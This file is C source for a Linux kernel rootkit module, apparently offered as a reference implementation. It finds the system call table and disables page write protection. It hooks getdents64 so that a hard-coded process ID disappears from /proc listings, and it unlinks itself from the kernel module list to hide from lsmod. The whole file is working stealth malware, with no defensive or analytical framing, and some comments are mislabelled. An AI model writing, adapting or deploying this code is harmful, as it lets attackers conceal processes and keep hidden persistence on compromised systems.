#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/init.h>
#include <linux/syscalls.h>
#include <linux/unistd.h>
#include <linux/version.h>
#include <asm/paravirt.h>
#include <linux/kprobes.h>
#include <linux/dirent.h>
#include <linux/slab.h>
#include <asm/uaccess.h>
#include <asm/ptrace.h>
#include <linux/kallsyms.h>
#include <asm/pgtable.h>

MODULE_LICENSE("GPL");
MODULE_AUTHOR("Vault-Ultra Reference");

// --- Definitions and Structures ---
// Process ID (PID) to hide - Set this to the PID you want to hide.
// NOTE: This must be set during execution. For this example, we use a placeholder.
#define HIDE_PID "420"
#define HIDE_PID_LEN (sizeof(HIDE_PID) - 1)


// --- System Call Hooking Prerequisites ---
// Address of the system call table
unsigned long *syscall_table;

// Original function pointer for getdents64
asmlinkage long (*orig_getdents64) (const struct pt_regs *);

static void set_addr_rw(unsigned long addr) {
    unsigned int level;
    pte_t *pte = lookup_address(addr, &level);
    if (pte) {
        if (!(pte->pte & _PAGE_RW)) {
            pte->pte |= _PAGE_RW;
        }
    }
}

static void set_addr_ro(unsigned long addr) {
    unsigned int level;
    pte_t *pte = lookup_address(addr, &level);
    if (pte) {
        pte->pte = pte->pte &~ _PAGE_RW;
    }
}

// --- The Hooked System Call (Our Rootkit Payload) ---
asmlinkage long hook_getdents64(const struct pt_regs *regs)
{
    // The syscall is invoked, and the results are returned as a list of directory entries.
    long ret = orig_getdents64(regs);

    // Check for success and valid buffer
    if (ret <= 0)
        return ret;

    // Buffer containing directory entries
    struct linux_dirent64 *dirent;
    long offset = 0;

    // Pointer to the start of the buffer
    char *dir_buf = (char *)regs->si;

    // Iterate through the directory entries in the buffer
    while (offset < ret) {
        dirent = (struct linux_dirent64 *)(dir_buf + offset);

        // Check 1: Hiding the specified PID directory from /proc
        if ((strncmp(dirent->d_name, HIDE_PID, HIDE_PID_LEN) == 0) && (dirent->d_name[HIDE_PID_LEN] == '\0') && (regs->di == 3)) {
            // Found the entry. Remove it by moving the subsequent entries up.
            long reclen = dirent->d_reclen;
            long remaining = ret - (offset + reclen);

            // Move memory: source is the record after the one we hide
            memmove(dirent, (char *)dirent + reclen, remaining);
            ret -= reclen; // Shorten the total length of the buffer
            continue;    // Start the loop over with the same offset
        }
        offset += dirent->d_reclen;
    }

    return ret; // Return the modified length/buffer
}

// --- Module Initialization and Cleanup ---
static int __init rootkit_init(void)
{
    // 1. Find the System Call Table
    syscall_table = (unsigned long*)kallsyms_lookup_name("sys_call_table");

    if (!syscall_table) {
        printk(KERN_ERR "Vault: Syscall table not found.\n");
        return -ENOENT;
    }

    // 2. Hide the Module from the lsmod command
    // By unlinking the module's internal list structure from the kernel's list.
    list_del_init(&__this_module.list);

    // 3. Hook the System Call
    // Disable write protection for the System Call Table memory area
    set_addr_rw((unsigned long)syscall_table);

    // Save the original function pointer
    orig_getdents64 = (void *)syscall_table[__NR_getdents64];

    // Replace the pointer with our hook function
    syscall_table[__NR_getdents64] = (unsigned long)hook_getdents64;

    // Re-enable write protection
    set_addr_ro((unsigned long)syscall_table);

    printk(KERN_INFO "Vault: Rootkit initialized. PID %s hidden.\n", HIDE_PID);
    return 0;
}

static void __exit rootkit_exit(void)
{
    // 1. Unhook the System Call
    // Re-enable write protection
    set_addr_rw((unsigned long)syscall_table);

    // Restore the original function pointer
    syscall_table[__NR_getdents64] = (unsigned long)orig_getdents64;

    // Re-enable write protection
    set_addr_ro((unsigned long)syscall_table);

    printk(KERN_INFO "Vault: Rootkit removed.\n");
}

module_init(rootkit_init);
module_exit(rootkit_exit);